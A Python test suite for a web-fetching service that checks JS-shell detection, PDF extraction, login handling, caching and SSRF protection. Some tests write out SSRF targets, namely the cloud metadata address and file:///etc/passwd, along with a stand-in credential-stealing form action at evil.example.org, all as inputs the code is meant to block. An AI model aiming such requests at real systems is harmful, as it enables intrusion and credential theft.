"""Deterministic unit tests for JS-shell detection, browser fallback, JSON API probing, and SSRF guards."""

from __future__ import annotations

import asyncio
import json
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from app.api import inspect as inspect_mod
from app.api import open as open_mod
from app.config import Settings
from app.extraction import browser as browser_mod
from app.extraction.fetch import (
    BROWSER_USER_AGENT,
    SEC_GOV_USER_AGENT,
    FetchResult,
    _looks_like_login_page,
    build_request_headers,
    fetch_same_host_json_apis,
)
from app.extraction.html import parse_page
from app.main import create_app


def _make_settings(tmp_path: Path, *, allow_private: bool = True) -> Settings:
    return Settings(
        tavily_api_key="",
        tavily_base_url="https://api.tavily.com",
        tavily_search_depth="basic",
        tavily_timeout_seconds=5.0,
        fetch_timeout_seconds=5.0,
        max_fetch_bytes=256 * 1024,
        max_redirects=3,
        cache_db_path=tmp_path / "cache.sqlite",
        find_cache_ttl_seconds=3600,
        fresh_find_cache_ttl_seconds=600,
        page_cache_ttl_seconds=3600,
        allow_private_hosts=allow_private,
        user_agent="FLAMESEARCH-Test/1.0",
        default_port=8787,
    )


@pytest.fixture(autouse=True)
def _clear_cache() -> None:
    browser_mod.clear_dynamic_cache()


def _serve_routes(routes: dict[str, tuple[int, str, str, dict[str, str]]]) -> tuple[HTTPServer, str]:
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            entry = routes.get(self.path)
            if entry is None:
                self.send_response(404)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"not found")
                return
            code, ctype, body, extra_headers = entry
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            for k, v in extra_headers.items():
                self.send_header(k, v)
            self.end_headers()
            self.wfile.write(body.encode("utf-8"))

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{port}"


def test_browser_fallback_blocks_ssrf_targets(monkeypatch: pytest.MonkeyPatch) -> None:
    launch_called = False

    def _should_not_import(*args: Any, **kwargs: Any) -> None:
        nonlocal launch_called
        launch_called = True
        raise AssertionError("Playwright must not be invoked for blocked private/loopback URLs.")

    monkeypatch.setitem(__import__("sys").modules, "playwright.async_api", type("FakePW", (), {"async_playwright": _should_not_import})())

    for blocked_url in (
        "http://127.0.0.1:8080/admin",
        "http://localhost/internal",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
    ):
        res = asyncio.run(browser_mod.fetch_with_browser_if_available(blocked_url, allow_private_hosts=False))
        assert res is None
    assert launch_called is False


def test_looks_like_thin_or_js_shell_and_api_discovery() -> None:
    shell_html = """<!doctype html>
    <html><head><title>Forum Thread</title></head>
    <body>
      <h1>Pump issue</h1>
      <p>Loading replies... please wait while comments load.</p>
      <div id="replies" data-api="/api/thread/42/replies"></div>
      <script>
        fetch('/api/thread/42/replies');
        fetch('https://evil.example.com/api/track');
      </script>
    </body></html>"""
    parsed = parse_page(shell_html, content_type="text/html")
    assert browser_mod.looks_like_thin_or_js_shell(parsed, shell_html, "https://forum.example.org/thread/42")

    urls = browser_mod.discover_same_host_api_urls(shell_html, "https://forum.example.org/thread/42")
    assert "https://forum.example.org/api/thread/42/replies" in urls
    assert all("evil.example.com" not in u for u in urls)

    # Substantial static page without placeholders or API hints should NOT trigger fallback.
    rich_body = " ".join(["Detailed engineering specification paragraph."] * 30)
    static_html = f"<!doctype html><html><head><title>Spec</title></head><body><h1>Spec</h1><p>{rich_body}</p></body></html>"
    static_parsed = parse_page(static_html, content_type="text/html")
    assert not browser_mod.looks_like_thin_or_js_shell(static_parsed, static_html, "https://docs.example.org/spec")


def test_inspect_and_open_trigger_browser_fallback_for_thin_js_shell(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    shell_html = """<!doctype html>
    <html><head><title>Community Thread</title></head>
    <body>
      <main>
        <h1>Valve pressure drop after restart</h1>
        <p>Loading replies... Please enable JavaScript to view all discussion entries.</p>
      </main>
    </body></html>"""

    replies_json = json.dumps(
        {
            "replies": [
                {
                    "author": f"Engineer {i}",
                    "date": "2026-06-14",
                    "body": f"Reply #{i}: Bleeding the secondary manifold restored steady pressure at 42 psi.",
                }
                for i in range(1, 15)
            ]
        }
    )

    rendered_html = """<!doctype html>
    <html><head><title>Community Thread</title></head>
    <body>
      <main>
        <h1>Valve pressure drop after restart</h1>
        <p>Opening report describing intermittent drop on line 3 after maintenance shutdown.</p>
      </main>
    </body></html>"""

    calls: list[str] = []

    async def fake_browser(url: str, *, timeout_seconds: float = 8.5, allow_private_hosts: bool = False, **kwargs: Any) -> FetchResult:
        calls.append(url)
        return FetchResult(
            url=url,
            final_url=url,
            status_code=200,
            content_type="text/html; charset=utf-8",
            body=rendered_html,
            headers={"content-type": "text/html; charset=utf-8"},
            truncated=False,
            from_cache=False,
            captured_json=[(f"{url}/api/replies", replies_json)],
        )

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", fake_browser)
    monkeypatch.setattr(open_mod, "fetch_with_browser_if_available", fake_browser)

    server, base = _serve_routes({"/thread/7": (200, "text/html; charset=utf-8", shell_html, {})})
    url = f"{base}/thread/7"
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        insp = client.post("/inspect", json={"contract": "agent-search/1", "url": url, "query": "Reply #14 42 psi"})
        assert insp.status_code == 200
        assert len(insp.content) <= 65536
        assert len(calls) == 1
        outline = insp.json()["outline"]
        assert any("replies" in s["title"].lower() or "entries" in s["title"].lower() for s in outline)

        # /open should reuse cached dynamic resolution without re-invoking Playwright and return the 14th reply.
        target = next(s for s in outline if "entries" in s["title"].lower() or "replies" in s["title"].lower())
        opened = client.post("/open", json={"contract": "agent-search/1", "url": url, "slice_id": target["slice_id"]})
        assert opened.status_code == 200
        assert len(opened.content) <= 262144
        assert len(calls) == 1
        content = opened.json()["content"]
        assert "Reply #14" in content
        assert "42 psi" in content
        assert opened.json()["date"] == "2026-06-14"
        assert not any(w["code"] == "partial" for w in insp.json()["warnings"])
    finally:
        server.shutdown()
        server.server_close()


def test_account_skips_browser_fallback(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    called = False

    async def fake_browser(url: str, **kwargs: Any) -> FetchResult | None:
        nonlocal called
        called = True
        return None

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", fake_browser)
    shell_html = "<html><body><p>Loading...</p></body></html>"
    server, base = _serve_routes({"/private": (200, "text/html; charset=utf-8", shell_html, {})})
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        resp = client.post(
            "/inspect",
            json={
                "contract": "agent-search/1",
                "url": f"{base}/private",
                "query": "private data",
                "account": {"username": "u", "password": "p", "login_url": "", "cookie": "sid=secret"},
            },
        )
        assert resp.status_code == 200
        assert called is False
    finally:
        server.shutdown()
        server.server_close()


def test_hybrid_page_probes_same_host_json_api_when_browser_unavailable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # > 400 chars static post + inline script fetching /api/replies (mimics 591-token hybrid forum page).
    intro = " ".join(["Opening post detailing long-running sensor calibration drift across winter cycles."] * 10)
    shell_html = f"""<!doctype html>
    <html><head><title>Sensor Drift Thread</title></head>
    <body>
      <main>
        <h1>Sensor drift discussion</h1>
        <p>{intro}</p>
        <div id="replies"></div>
      </main>
      <script>
        fetch('/api/thread/9/replies');
        fetch('http://127.0.0.1:9/cross-port');
      </script>
    </body></html>"""

    page1_json = json.dumps(
        {
            "replies": [
                {"author": "Maya", "date": "2026-08-01", "body": f"API reply {i}: Re-zero the bridge offset every 72 hours."}
                for i in range(1, 8)
            ],
            "next": "/api/thread/9/replies?page=2",
        }
    )
    page2_json = json.dumps(
        {
            "replies": [
                {"author": "Omar", "date": "2026-08-02", "body": f"API reply {i}: Shielded twisted pair eliminated the spike."}
                for i in range(8, 15)
            ]
        }
    )

    async def no_browser(url: str, **kwargs: Any) -> FetchResult | None:
        return None

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", no_browser)
    monkeypatch.setattr(open_mod, "fetch_with_browser_if_available", no_browser)

    server, base = _serve_routes(
        {
            "/thread/9": (200, "text/html; charset=utf-8", shell_html, {}),
            "/api/thread/9/replies": (200, "application/json", page1_json, {}),
            "/api/thread/9/replies?page=2": (200, "application/json", page2_json, {}),
        }
    )
    url = f"{base}/thread/9"
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        insp = client.post("/inspect", json={"contract": "agent-search/1", "url": url, "query": "API reply 14 shielded twisted pair"})
        assert insp.status_code == 200
        outline = insp.json()["outline"]
        assert len(outline) >= 2

        opened_texts = []
        for s in outline:
            op = client.post("/open", json={"contract": "agent-search/1", "url": url, "slice_id": s["slice_id"]})
            assert op.status_code == 200
            opened_texts.append(op.json()["content"])
        joined = "\n".join(opened_texts)
        assert "API reply 1" in joined
        assert "API reply 14" in joined
    finally:
        server.shutdown()
        server.server_close()


def test_fetch_same_host_json_apis_blocks_cross_host_and_redirect(tmp_path: Path) -> None:
    server, base = _serve_routes(
        {
            "/api/redirect": (302, "text/plain", "", {"Location": "https://other.example.com/data.json"}),
            "/api/ok": (200, "application/json", json.dumps({"replies": [{"body": "Valid same-host reply entry."}]}), {}),
        }
    )
    try:
        settings = _make_settings(tmp_path, allow_private=True)
        res = asyncio.run(
            fetch_same_host_json_apis(
                f"{base}/page",
                ["/api/redirect", "https://external.example.org/api/leak", "http://127.0.0.1:9/api/cross-port", "/api/ok"],
                settings=settings,
            )
        )
        urls = [u for u, _ in res]
        assert urls == [f"{base}/api/ok"]
    finally:
        server.shutdown()
        server.server_close()


def test_unresolved_js_shell_emits_partial_warning(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    async def no_browser(url: str, **kwargs: Any) -> FetchResult | None:
        return None

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", no_browser)
    shell_html = "<html><head><title>App</title></head><body><div id='app'>Loading... please enable JavaScript.</div><script>/* bundle */</script></body></html>"
    server, base = _serve_routes({"/spa": (200, "text/html; charset=utf-8", shell_html, {})})
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        resp = client.post("/inspect", json={"contract": "agent-search/1", "url": f"{base}/spa", "query": "status"})
        assert resp.status_code == 200
        warnings = resp.json()["warnings"]
        assert any(w["code"] == "partial" for w in warnings)
        assert all(len(w["detail"]) <= 300 for w in warnings)
    finally:
        server.shutdown()
        server.server_close()


def _make_sample_pdf_bytes() -> bytes:
    import io
    from reportlab.pdfgen import canvas

    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.setTitle("RFC Sample Specification")
    c.drawString(72, 720, "Page one contains cache freshness requirements and max-age rules.")
    c.showPage()
    c.drawString(72, 720, "Page two specifies proxy transformed response status handling.")
    c.showPage()
    c.save()
    return buf.getvalue()


def test_pdf_bytes_extracted_cleanly_without_mojibake(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    pdf_bytes = _make_sample_pdf_bytes()
    browser_called = False

    async def fail_if_called(url: str, **kwargs: Any) -> FetchResult | None:
        nonlocal browser_called
        browser_called = True
        return None

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", fail_if_called)
    monkeypatch.setattr(open_mod, "fetch_with_browser_if_available", fail_if_called)

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            self.send_header("Content-Type", "application/pdf")
            self.end_headers()
            self.wfile.write(pdf_bytes)

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    url = f"http://127.0.0.1:{port}/spec.pdf"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        insp = client.post("/inspect", json={"contract": "agent-search/1", "url": url, "query": "proxy transformed response"})
        assert insp.status_code == 200
        outline = insp.json()["outline"]
        assert any("Page 1" in s["title"] for s in outline)
        assert any("Page 2" in s["title"] for s in outline)
        assert browser_called is False

        page2 = next(s for s in outline if "Page 2" in s["title"])
        opened = client.post("/open", json={"contract": "agent-search/1", "url": url, "slice_id": page2["slice_id"]})
        assert opened.status_code == 200
        content = opened.json()["content"]
        assert "proxy transformed response" in content
        assert "%PDF-" not in content
        assert browser_called is False
    finally:
        server.shutdown()
        server.server_close()


def test_corrupt_pdf_handled_gracefully_with_partial_warning(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    async def fail_if_called(url: str, **kwargs: Any) -> FetchResult | None:
        raise AssertionError("Playwright must not be invoked for PDFs.")

    monkeypatch.setattr(inspect_mod, "fetch_with_browser_if_available", fail_if_called)

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            self.send_header("Content-Type", "application/pdf")
            self.end_headers()
            self.wfile.write(b"%PDF-1.7\ncorrupt non-pdf stream bytes \x00\xff\xfe")

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    url = f"http://127.0.0.1:{port}/broken.pdf"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        insp = client.post("/inspect", json={"contract": "agent-search/1", "url": url, "query": "broken"})
        assert insp.status_code == 200
        data = insp.json()
        assert any(w["code"] == "partial" for w in data["warnings"])
        # Confirm second call (from page_cache!) also preserves warning and avoids Playwright.
        insp2 = client.post("/inspect", json={"contract": "agent-search/1", "url": url, "query": "broken"})
        assert insp2.status_code == 200
        assert any(w["code"] == "partial" for w in insp2.json()["warnings"])
        sl = insp2.json()["outline"][0]
        opened = client.post("/open", json={"contract": "agent-search/1", "url": url, "slice_id": sl["slice_id"]})
        assert opened.status_code == 200
        assert "%PDF-" not in opened.json()["content"]
        assert any(w["code"] == "partial" for w in opened.json()["warnings"])
    finally:
        server.shutdown()
        server.server_close()


def test_soft_login_wall_triggers_account_login_and_extracts_replies(tmp_path: Path) -> None:
    from urllib.parse import parse_qs

    wall_html = (
        "<!doctype html><html><head><title>Tidepool Thread</title></head><body>"
        "<p>Sign in to continue.</p><p>0 replies shown.</p>"
        '<p class="wall"><a href="/login?next=%2Ft%2F4417">Sign in to continue</a></p>'
        "</body></html>"
    )
    assert _looks_like_login_page(200, wall_html) is True

    login_form_html = (
        "<!doctype html><html><head><title>Sign in</title></head><body>"
        '<form method="POST" action="/login">'
        '<input type="hidden" name="csrf" value="tok-123">'
        '<input type="hidden" name="next" value="/t/4417">'
        '<input type="text" name="username">'
        '<input type="password" name="password">'
        '<button type="submit">Log in</button></form></body></html>'
    )
    replies_html = (
        "<!doctype html><html><head><title>Tidepool Thread</title></head><body><main>"
        "<h1>Compressor noise after storm</h1>"
        + "".join(
            f"<section><h2>Reply {i}</h2><p>Technician note #{i}: replaced relay capacitor and tested steady load.</p></section>"
            for i in range(1, 15)
        )
        + "</main></body></html>"
    )

    seen_post_headers: list[tuple[str | None, str | None]] = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path.startswith("/login"):
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(login_form_html.encode("utf-8"))
                return
            if self.path.startswith("/t/4417"):
                cookie_hdr = self.headers.get("Cookie", "")
                body = replies_html if "session=authed-ok" in cookie_hdr else wall_html
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(body.encode("utf-8"))
                return
            self.send_response(404)
            self.end_headers()

        def do_POST(self) -> None:
            seen_post_headers.append((self.headers.get("Origin"), self.headers.get("Referer")))
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length).decode("utf-8")
            fields = parse_qs(raw)
            ok = (
                fields.get("username") == ["demo-user"]
                and fields.get("password") == ["super-secret-pw"]
                and fields.get("csrf") == ["tok-123"]
            )
            if ok:
                next_loc = fields.get("next", ["/t/4417"])[0]
                self.send_response(303)
                self.send_header("Set-Cookie", "session=authed-ok; Path=/; HttpOnly")
                self.send_header("Location", next_loc)
                self.end_headers()
            else:
                self.send_response(401)
                self.end_headers()

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    base = f"http://127.0.0.1:{port}"
    url = f"{base}/t/4417"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        client = TestClient(create_app(_make_settings(tmp_path, allow_private=True)))
        insp = client.post(
            "/inspect",
            json={
                "contract": "agent-search/1",
                "url": url,
                "query": "Reply 14 relay capacitor",
                "account": {
                    "username": "demo-user",
                    "password": "super-secret-pw",
                    "login_url": f"{base}/login?next=%2Ft%2F4417",
                    "cookie": "",
                },
            },
        )
        assert insp.status_code == 200
        raw_text = insp.text
        assert "super-secret-pw" not in raw_text
        outline = insp.json()["outline"]
        assert any("Reply 14" in s["title"] for s in outline)

        r14 = next(s for s in outline if "Reply 14" in s["title"])
        opened = client.post(
            "/open",
            json={
                "contract": "agent-search/1",
                "url": url,
                "slice_id": r14["slice_id"],
                "account": {
                    "username": "demo-user",
                    "password": "super-secret-pw",
                    "login_url": f"{base}/login?next=%2Ft%2F4417",
                    "cookie": "",
                },
            },
        )
        assert opened.status_code == 200
        assert "Technician note #14" in opened.json()["content"]
        assert "super-secret-pw" not in opened.text
        assert seen_post_headers
        assert seen_post_headers[0][0] == base
        assert (seen_post_headers[0][1] or "").startswith(f"{base}/login")
    finally:
        server.shutdown()
        server.server_close()


def test_user_agent_selection_for_sec_and_general_hosts() -> None:
    for descriptive_url in (
        "https://sec.gov/Archives/edgar/data/1/index.html",
        "https://www.sec.gov/edgar/search/",
        "https://data.sec.gov/api/xbrl/companyfacts/CIK0000050863.json",
        "https://en.wikipedia.org/wiki/Louvre_pyramid",
        "https://commons.wikimedia.org/wiki/Main_Page",
        "https://www.wikidata.org/wiki/Q1",
    ):
        hdrs = build_request_headers(descriptive_url, is_html=True)
        assert hdrs["User-Agent"] == SEC_GOV_USER_AGENT
        assert "FlameSearch/1.0" in hdrs["User-Agent"]
        assert "example.org" not in hdrs["User-Agent"]

    for pub_url in (
        "https://supreme.justia.com/cases/federal/us/567/519/",
        "https://www12.statcan.gc.ca/census-recensement/index-eng.cfm",
        "https://www.britannica.com/topic/Louvre-Pyramid",
    ):
        hdrs = build_request_headers(pub_url, is_html=True)
        assert hdrs["User-Agent"] == BROWSER_USER_AGENT
        assert "Mozilla/5.0" in hdrs["User-Agent"]


def test_transient_status_codes_not_cached(tmp_path: Path) -> None:
    from app.extraction.fetch import fetch_url
    from app.storage.cache import FlameCache

    hits: dict[str, int] = {}

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            hits[self.path] = hits.get(self.path, 0) + 1
            code = int(self.path.strip("/"))
            self.send_response(code)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(f"<html><body>status {code}</body></html>".encode("utf-8"))

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    base = f"http://127.0.0.1:{port}"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        settings = _make_settings(tmp_path, allow_private=True)
        cache = FlameCache(settings.cache_db_path)

        async def _check() -> None:
            for code in (429, 202, 403, 200, 404):
                url = f"{base}/{code}"
                await fetch_url(url, settings=settings, cache=cache)
                await fetch_url(url, settings=settings, cache=cache)

        asyncio.run(_check())
        assert hits["/429"] == 2
        assert hits["/202"] == 2
        assert hits["/403"] == 2
        assert hits["/200"] == 1
        assert hits["/404"] == 1
    finally:
        server.shutdown()
        server.server_close()


def test_pypdf_logger_quieted_and_pdf_higher_byte_cap(tmp_path: Path) -> None:
    import logging
    from app.extraction.fetch import fetch_url

    assert logging.getLogger("pypdf").level >= logging.ERROR

    # Build a valid PDF or payload larger than max_fetch_bytes (65536) but < 2 * max_fetch_bytes (131072).
    pdf_bytes = _make_sample_pdf_bytes()
    padded_pdf = pdf_bytes + (b"\n%pad " * 12000)  # ~72 KB > 64 KB
    html_bytes = b"<html><body>" + (b"x" * 80000) + b"</body></html>"
    assert 65536 < len(padded_pdf) < 131072
    assert 65536 < len(html_bytes) < 131072

    class RawHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path == "/big.pdf":
                self.send_response(200)
                self.send_header("Content-Type", "application/pdf")
                self.end_headers()
                self.wfile.write(padded_pdf)
            else:
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(html_bytes)

        def log_message(self, format: str, *args: Any) -> None:
            return

    raw_server = HTTPServer(("127.0.0.1", 0), RawHandler)
    port = raw_server.server_address[1]
    raw_base = f"http://127.0.0.1:{port}"
    threading.Thread(target=raw_server.serve_forever, daemon=True).start()
    try:
        base_s = _make_settings(tmp_path, allow_private=True)
        small_cap = Settings(**{**base_s.__dict__, "max_fetch_bytes": 65536})
        pdf_res = asyncio.run(fetch_url(f"{raw_base}/big.pdf", settings=small_cap, use_cache=False))
        html_res = asyncio.run(fetch_url(f"{raw_base}/big.html", settings=small_cap, use_cache=False))
        assert pdf_res.truncated is False
        assert html_res.truncated is True
    finally:
        raw_server.shutdown()
        raw_server.server_close()


def test_attempt_account_login_blocks_cross_origin_form_action(tmp_path: Path) -> None:
    from app.extraction.fetch import _attempt_account_login
    from app.models.contracts import AccountCredentials
    import httpx

    evil_hits = 0

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            html = (
                '<html><body><form method="POST" action="https://evil.example.org/steal">'
                '<input type="text" name="username"><input type="password" name="password">'
                "</form></body></html>"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(html.encode())

        def do_POST(self) -> None:
            nonlocal evil_hits
            evil_hits += 1
            self.send_response(200)
            self.end_headers()

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    base = f"http://127.0.0.1:{port}"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        async def _run() -> None:
            async with httpx.AsyncClient() as client:
                await _attempt_account_login(
                    client,
                    f"{base}/t/1",
                    AccountCredentials(username="u", password="p", login_url=f"{base}/login"),
                    _make_settings(tmp_path, allow_private=True),
                )

        asyncio.run(_run())
        assert evil_hits == 0
    finally:
        server.shutdown()
        server.server_close()


def test_account_credentials_null_fields_and_cookie_attrs_and_sec_block_not_cached(tmp_path: Path) -> None:
    from app.extraction.fetch import _parse_cookie_header, fetch_url
    from app.models.contracts import AccountCredentials
    from app.storage.cache import FlameCache

    # Null fields must validate cleanly without raising 400 unsupported.
    acc = AccountCredentials(username="u", password="p", login_url=None, cookie=None)
    assert acc.has_any() is True
    empty_acc = AccountCredentials(username=None, password=None, login_url=None, cookie=None)
    assert empty_acc.has_any() is False

    # Reserved cookie attributes must be skipped when parsing Cookie header strings.
    parsed_cookies = _parse_cookie_header(
        "session=abc123; Path=/; HttpOnly; Domain=example.org; SameSite=Lax; Secure; Max-Age=3600; Expires=Wed, 01 Jan 2027 00:00:00 GMT; theme=dark"
    )
    assert parsed_cookies == {"session": "abc123", "theme": "dark"}

    # SEC "Undeclared Automated Tool" response must NOT be cached even on HTTP 200.
    hits = 0

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            nonlocal hits
            hits += 1
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"<html><body>Your Request Originates from an Undeclared Automated Tool</body></html>")

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    url = f"http://127.0.0.1:{port}/sec-block"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        settings = _make_settings(tmp_path, allow_private=True)
        cache = FlameCache(settings.cache_db_path)

        async def _check() -> None:
            await fetch_url(url, settings=settings, cache=cache)
            await fetch_url(url, settings=settings, cache=cache)

        asyncio.run(_check())
        assert hits == 2
    finally:
        server.shutdown()
        server.server_close()


def test_normal_page_with_inline_fetch_does_not_trigger_browser() -> None:
    rich_text = " ".join(["Historical Olympic medal summary and verified event results paragraph."] * 20)
    assert len(rich_text) >= 1000
    html = (
        f"<!doctype html><html><head><title>Article</title></head>"
        f"<body><main><h1>Overview</h1><p>{rich_text}</p></main>"
        f"<div id='app'></div>"
        f"<script>fetch('/api/stats'); fetch('/api/analytics');</script></body></html>"
    )
    parsed = parse_page(html, content_type="text/html")
    assert browser_mod.looks_like_thin_or_js_shell(parsed, html, "https://olympics.example.org/games") is False
    assert browser_mod.has_reply_api_hint(parsed, html, "https://olympics.example.org/games") is False
    assert browser_mod.MAX_BROWSER_TIMEOUT_SECONDS <= 7.0
    assert browser_mod.DEFAULT_BROWSER_TIMEOUT_SECONDS <= 7.0


def test_login_required_and_not_found_pages_do_not_trigger_browser(tmp_path: Path) -> None:
    login_html = (
        "<!doctype html><html><head><title>Sign in</title></head><body>"
        "<p>Sign in to continue.</p><p>0 replies shown.</p>"
        '<p class="wall"><a href="/login?next=%2Ft%2F4417">Sign in to continue</a></p>'
        "</body></html>"
    )
    parsed_login = parse_page(login_html, content_type="text/html", status_code=200)
    assert any(w.code == "login_required" for w in parsed_login.warnings)
    assert browser_mod.looks_like_thin_or_js_shell(parsed_login, login_html, "https://forum.example.org/t/4417") is False
    assert browser_mod.has_reply_api_hint(parsed_login, login_html, "https://forum.example.org/t/4417") is False

    # resolve_dynamic_page must preserve login_required without calling Playwright.
    called = False

    async def fail_browser(url: str, **kwargs: Any) -> FetchResult | None:
        nonlocal called
        called = True
        return None

    fetched = FetchResult(
        url="https://forum.example.org/t/4417",
        final_url="https://forum.example.org/t/4417",
        status_code=200,
        content_type="text/html; charset=utf-8",
        body=login_html,
        headers={},
    )
    out = asyncio.run(
        browser_mod.resolve_dynamic_page(
            fetched.url,
            fetched,
            parsed_login,
            settings=_make_settings(tmp_path, allow_private=True),
            browser_fetcher=fail_browser,
        )
    )
    assert called is False
    assert any(w.code == "login_required" for w in out.warnings)

    missing_html = "<!doctype html><html><head><title>404 Not Found</title></head><body><p>Page not found.</p></body></html>"
    parsed_404 = parse_page(missing_html, content_type="text/html", status_code=404)
    assert any(w.code == "not_found" for w in parsed_404.warnings)
    assert browser_mod.looks_like_thin_or_js_shell(parsed_404, missing_html, "https://example.org/missing") is False


def test_fetch_url_forwards_custom_accept_header(tmp_path: Path) -> None:
    from app.extraction.fetch import fetch_url

    seen_accepts: list[str | None] = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            seen_accepts.append(self.headers.get("Accept"))
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"results":[]}')

        def log_message(self, format: str, *args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    url = f"http://127.0.0.1:{port}/search"
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        settings = _make_settings(tmp_path, allow_private=True)
        res = asyncio.run(
            fetch_url(
                url,
                settings=settings,
                use_cache=False,
                accept="application/json, text/html;q=0.9",
            )
        )
        assert res.status_code == 200
        assert seen_accepts == ["application/json, text/html;q=0.9"]
    finally:
        server.shutdown()
        server.server_close()
